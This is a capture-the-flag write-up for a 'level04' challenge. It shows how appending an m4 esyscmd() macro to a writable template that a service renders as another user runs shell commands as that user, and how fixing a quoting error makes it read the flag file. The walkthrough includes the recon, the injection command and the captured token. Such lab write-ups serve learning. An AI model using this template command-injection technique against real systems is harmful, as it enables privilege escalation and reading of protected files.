## 1. Recon

Standard move: find everything tied to the next user.

```console
level04@snowcrash:~$ find / -user flag04 -o -group flag04 -o -group babel 2>/dev/null
/home/flag04                              # no access
/var/lib/babel/templates/template.m4
/var/lib/babel/output.conf
```

`template.m4` is the lead — and it's writable by me, while babel renders it as `flag04`:

```console
level04@snowcrash:~$ ls -l /var/lib/babel/templates/template.m4
-rw-rw-r-- 1 flag04 level04 2663 Jan  1  2042 template.m4
```

## 2. Read the template

```console
level04@snowcrash:~$ cat /var/lib/babel/templates/template.m4
dnl babel server configuration template
define(`SERVER_NAME', `babel.local')dnl
define(`LISTEN_PORT', `8080')dnl
...
# ... nginx-style config body referencing the macros ...
```

Ordinary m4: a stack of `define()` tunables feeding an nginx config. The config is a red herring — the point is that babel expands *anything* I add to this file, and does it as `flag04`.

## 3. First attempt — the error that stumped me

m4's `esyscmd(cmd)` runs `cmd` in a shell and pastes the output back. I appended a read of the flag and waited for babel to re-render:

```console
level04@snowcrash:~$ echo "esyscmd('ls /home/flag04/.flag')" >> template.m4
level04@snowcrash:~$ tail -n 1 /var/lib/babel/output.conf
sh: 1: ls /home/flag04/.flag: not found
```

Two words — the shell should have split `ls` from its path. It didn't.

## 4. The quoting I'd gotten wrong

m4's quote pair is **backtick (`` ` ``) to apostrophe (`'`)**, not apostrophe-to-apostrophe. My leading `'` never opened a quote, so the apostrophes reached the shell literally and it treated the whole string as one command name. I fixed the line to open with a backtick:

```m4
esyscmd(`cat /home/flag04/.flag')
```

## 5. Fire it and read the flag

Saved the template, let babel re-render, and read the output — the flag sat on the last line, exactly where my macro expanded:

```console
level04@snowcrash:~$ cat /var/lib/babel/output.conf
...
    }
}
ne2searoevaevoem4ov4ar8ap
```

Token is: ne2searoevaevoem4ov4ar8ap
